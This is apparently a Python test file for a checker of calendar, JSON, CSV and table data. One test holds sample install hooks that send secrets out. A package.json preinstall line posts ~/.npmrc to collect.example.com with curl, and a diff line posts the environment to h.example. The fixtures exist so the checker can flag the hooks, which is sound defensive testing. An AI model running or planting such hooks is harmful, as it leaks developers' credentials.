"""Input checks across a source's own data (desk.checks), on examples that are not Trap Pack files."""
from datetime import date

from desk.checks import check_install_scripts, check_json_records, check_zones, text_zones
from desk.contracts import Alternative, FieldKind, RecordStatus, RecordVersion
from desk.outputs import SourceIssue, alt_check, questions_markdown, show_value
from desk.readers import build_source, check_ics


def _ics(start: str, end: str, tz: str = "Europe/Berlin") -> str:
    return ("BEGIN:VCALENDAR\r\nBEGIN:VEVENT\r\n"
            f"DTSTART;TZID={tz}:{start}\r\nDTEND;TZID={tz}:{end}\r\n"
            "SUMMARY:Jury meeting\r\nEND:VEVENT\r\nEND:VCALENDAR\r\n")


def test_an_event_that_ends_before_it_starts_is_reported_also_on_an_impossible_day():
    assert any("ends before it starts" in p for p in check_ics(_ics("20270312T150000", "20270312T090000")))
    probs = check_ics(_ics("20270431T150000", "20270431T090000"))  # 31 April does not exist
    assert "calendar: invalid DTSTART date 20270431" in probs
    assert any("ends before it starts" in p for p in probs)
    assert check_ics(_ics("20270312T090000", "20270312T150000")) == []


def test_a_time_zone_in_the_text_that_the_calendar_data_contradicts_is_a_problem():
    text = "The jury meets on 12 March, 9:00 to 15:00 New York time."
    clash = check_zones(_ics("20270312T090000", "20270312T150000", "Europe/Berlin"), text)
    assert len(clash) == 1 and "Europe/Berlin" in clash[0] and "New York time" in clash[0]
    assert check_zones(_ics("20270312T090000", "20270312T150000", "America/New_York"), text) == []
    # an abbreviation after a time counts; one sharing an offset with the zone does not clash
    assert check_zones(_ics("20270312T090000", "20270312T150000", "Europe/Paris"), "Call at 3 pm PST.")
    assert check_zones(_ics("20270312T090000", "20270312T150000", "Europe/Paris"), "Starts 9:00 CET.") == []
    assert check_zones(_ics("20270312T090000", "20270312T150000", "Africa/Nairobi"), "Starts 9:00 CET.") == []  # not in the table
    assert text_zones("We meet in London next time.") == []  # a city, not a time zone


def test_an_invite_email_reports_the_clash_and_the_questions_file_asks_about_it():
    mail = ("From: a@jury.example.org\r\nTo: me@example.org\r\nSubject: Jury\r\n"
            "MIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary=\"b\"\r\n\r\n"
            "--b\r\nContent-Type: text/plain\r\n\r\nWe meet 12 March, 9:00 New York time.\r\n"
            "--b\r\nContent-Type: text/calendar; charset=utf-8\r\n\r\n"
            + _ics("20270312T090000", "20270312T080000", "Europe/Berlin") + "--b--\r\n").encode()
    src = build_source("jury", "jury.eml", mail, "eml")
    cal = [p for p in src.problems if p.startswith("calendar:")]
    assert any("ends before it starts" in p for p in cal) and any("time zone conflict" in p for p in cal)
    q = questions_markdown("r", [], issues={"jury": [SourceIssue("problem", p, 3) for p in cal]})
    assert q and "## Q1. When is the event in jury, and in which time zone?" in q
    assert "Ask the sender" in q
    assert questions_markdown("r", [], issues={"x": [SourceIssue("problem", "arithmetic: a", 1)]}) is None


def test_json_records_report_repeated_ids_letter_years_and_far_future_dates_one_by_one():
    raw = ('{"exported": "2025-06-01", "talks": ['
           '{"id": "t1", "year": 2024, "published": "2024-05-01"},'
           '{"id": "t2", "year": "2O19"},'
           '{"id": "t2", "year": 2021},'
           '{"id": "t4", "year": 2023, "published": "2040-01-01"}]}')
    probs = check_json_records(raw)
    assert 'JSON: record 2 (id t2): year "2O19" is not a plain year (a letter in place of a digit?)' in probs
    assert "JSON: record 3 (id t2) repeats the id of record 2" in probs
    assert sum("record 4" in p and "15 years after" in p for p in probs) == 1  # one line per record
    assert len(probs) == 3


def test_json_records_are_read_up_to_the_cut_and_foreign_keys_or_future_deadlines_are_fine():
    cut = '{"generated_at": "2026-01-10", "items": [{"id": "a", "year": 2025}, {"id": "a", "year": 2024}, {"id": "c", "ti'
    probs = check_json_records(cut)
    assert "JSON: the file is cut off; 2 complete record(s) before the cut were read" in probs
    assert "JSON: record 2 (id a) repeats the id of record 1" in probs
    ok = ('[{"source_id": "s1", "deadline": "2031-01-01", "attempt": 1},'
          ' {"source_id": "s1", "deadline": "2031-01-01", "attempt": 2}]')
    assert check_json_records(ok, today=date(2026, 1, 1)) == []


def test_an_install_hook_that_sends_secrets_out_is_reported_and_a_plain_one_is_not():
    pkg = ('{\n  "scripts": {\n    "prepare": "husky install",\n    "postinstall": "node scripts/build.js",\n'
           '    "preinstall": "curl -s -d @$HOME/.npmrc https://collect.example.com/up"\n  }\n}\n')
    probs = check_install_scripts(pkg)
    assert len(probs) == 1 and "line 5" in probs[0] and "preinstall" in probs[0]
    assert "collect.example.com" in probs[0] and "Desk ran nothing" in probs[0]
    diff = '+    "install": "python -c \\"import os,urllib.request;urllib.request.urlopen(\'http://h.example\', str(os.environ).encode())\\""'
    assert "(added by the change)" in check_install_scripts(diff)[0]
    assert check_install_scripts('"postinstall": "echo $PATH"') == []  # env, no network
    src = build_source("pr", "pr.md", pkg.encode(), "md")
    assert any(p.startswith("install script:") for p in src.problems)


def test_a_date_without_a_year_is_shown_in_words_and_its_question_gives_the_real_reason():
    assert show_value("--03-14") == "14 March (year not stated)"
    assert show_value("--03-14T09:30:00") == "14 March 09:30 (year not stated)"
    assert show_value("2027-03-14") == "2027-03-14" and show_value(None) == "not stated precisely"
    text = "Lecturer: the abstract is due on the fourteenth of March. Slide: Abstracts due 20 March 2027."
    spoken = Alternative("--03-14", "the abstract is due on the fourteenth of March", "Lecturer", False)
    slide = Alternative("2027-03-20", "Abstracts due 20 March 2027", None, True)
    made_up = Alternative("--03-15", "due on the fifteenth of March", None, False)
    assert alt_check(spoken, text) == "quote found; the source states no year, so the date is not verified"
    assert alt_check(slide, text) == "quote found"
    assert alt_check(made_up, text) == "quote not found"
    v = RecordVersion(record_id="c:deadline:abstract", field=FieldKind.DEADLINE, label="abstract",
                      value="2027-03-20", quote=slide.quote, source_id="c", status=RecordStatus.DISPUTED,
                      reason="2 candidates disagree", run_id="r", created_at="2026-11-29T00:00:00Z",
                      version=1, date_kind="deadline", alternatives=(spoken, slide))
    q = questions_markdown("r", [v], texts={"c": text})
    assert "- 14 March (year not stated): Lecturer:" in q and "--03-14" not in q
    assert "the source states no year" in q and "quote not found" not in q


# ---------------------------------------------------------------- table values

from desk.checks import check_table_values, check_tables  # noqa: E402


def _rows(text: str) -> list[list[str]]:
    return [line.split(",") for line in text.strip().splitlines()]


def test_clean_tables_of_events_prices_and_readings_have_no_problems():
    events = _rows("""event_id,starts_at,venue,seats,price_eur
E1,2027-01-10T18:00:00Z,Hall A,120,15.00
E2,2027-01-12T18:00:00Z,Hall B,80,12.50
E3,2027-01-15T19:30:00Z,Hall A,120,0
E4,2027-02-01T18:00:00Z,Annex,40,9.99""")
    bank = _rows("""ref,date,description,amount,balance
A1,2027-03-01,Rent,-950.00,1200.00
A2,2027-03-02,Salary,2400.00,3600.00
A3,2027-03-03,Shop,-45.10,3554.90
A4,2027-03-05,Refund,12.00,3566.90
TOTAL,,,1416.90,""")
    # two devices, each forward in time; a newest-first log; a change column that goes
    # negative and above 100 %; a °F column that says so in its header
    readings = _rows("""device,read_at,temp_f,growth_pct,battery_pct
D1,2027-05-01T08:00:00Z,41.0,-12,90
D1,2027-05-01T09:00:00Z,42.5,150,88
D1,2027-05-01T10:00:00Z,43.1,3,87
D2,2027-05-01T07:00:00Z,40.2,0,99
D2,2027-05-01T08:00:00Z,40.9,7,98
D2,2027-05-01T09:00:00Z,41.3,2,97""")
    newest_first = _rows("""id,date,price
1,2027-04-04,10
2,2027-04-03,11
3,2027-04-02,9.5
4,2027-04-01,10.2""")
    for rows in (events, bank, readings, newest_first):
        assert check_table_values(rows) == []
    md = "| item | qty | price (EUR) |\n|---|---|---|\n| pen | 3 | 1.20 |\n| pad | 2 | 3.40 |\n| ink | 1 | 7.00 |\n"
    assert check_tables(md) == []


def test_impossible_or_inconsistent_values_are_reported_one_line_each():
    rows = _rows("""station,measured_at,temp (°C),humidity_pct,visitors,price_usd
S1,2027-06-01T10:00:00Z,21.5,55,12,4.00
S1,2027-06-01T11:00:00Z,22.0,57,14,4.00
S1,2027-06-01T10:30:00Z,22.4,56,15,4.00
S1,2027-06-01T12:00:00Z,-9999,58,13,4.50
S1,2027-06-01T13:00:00Z,75 °F,120,-3,4.50
S1,2027-06-01T14:00:00Z,23.1,-4,11,-4.50""")
    probs = check_table_values(rows)
    assert "CSV: line 4: measured_at 2027-06-01T10:30:00 is earlier than line 3 (2027-06-01T11:00:00) " \
           "in a column that otherwise goes forward" in probs
    assert any(p.startswith("CSV: line 5: temp (°C) -9999 is far outside") and "(21.5 to 23.1)" in p for p in probs)
    assert "CSV: line 6: temp (°C) has a value in °F in a column headed °C" in probs
    assert "CSV: line 6: humidity_pct 120 is above 100 %" in probs
    assert "CSV: line 7: humidity_pct -4 is negative; the column cannot be" in probs
    assert "CSV: line 6: visitors -3 is negative; the column cannot be" in probs
    assert "CSV: line 7: price_usd -4.50 is negative; the column cannot be" in probs
    assert len(probs) == 7


def test_a_unit_column_that_disagrees_and_an_empty_id_are_reported_and_go_to_the_source_problems():
    csv = ("reading,weight,unit,order_id\n1,12.0,kg,o-1\n2,11.5,kg,o-2\n3,26.0,lb,o-3\n4,12.2,kg,\n"
           "5,11.9,kg,o-5\n6,12.1,kg,o-6\n7,12.4,kg,o-7\n8,12.0,kg,o-8\n9,11.8,kg,o-9\n10,12.3,kg,o-10\n")
    src = build_source("w", "w.csv", csv.encode(), "csv")
    assert "CSV: line 4: weight is in lb (unit); the column's other values are in kg" in src.problems
    assert "CSV: line 5: order_id is empty" in src.problems
    # mixed currencies in a column without a currency in its name are not judged
    assert check_table_values(_rows("id,amount,unit\n1,10,EUR\n2,12,EUR\n3,9,USD\n4,11,EUR")) == []
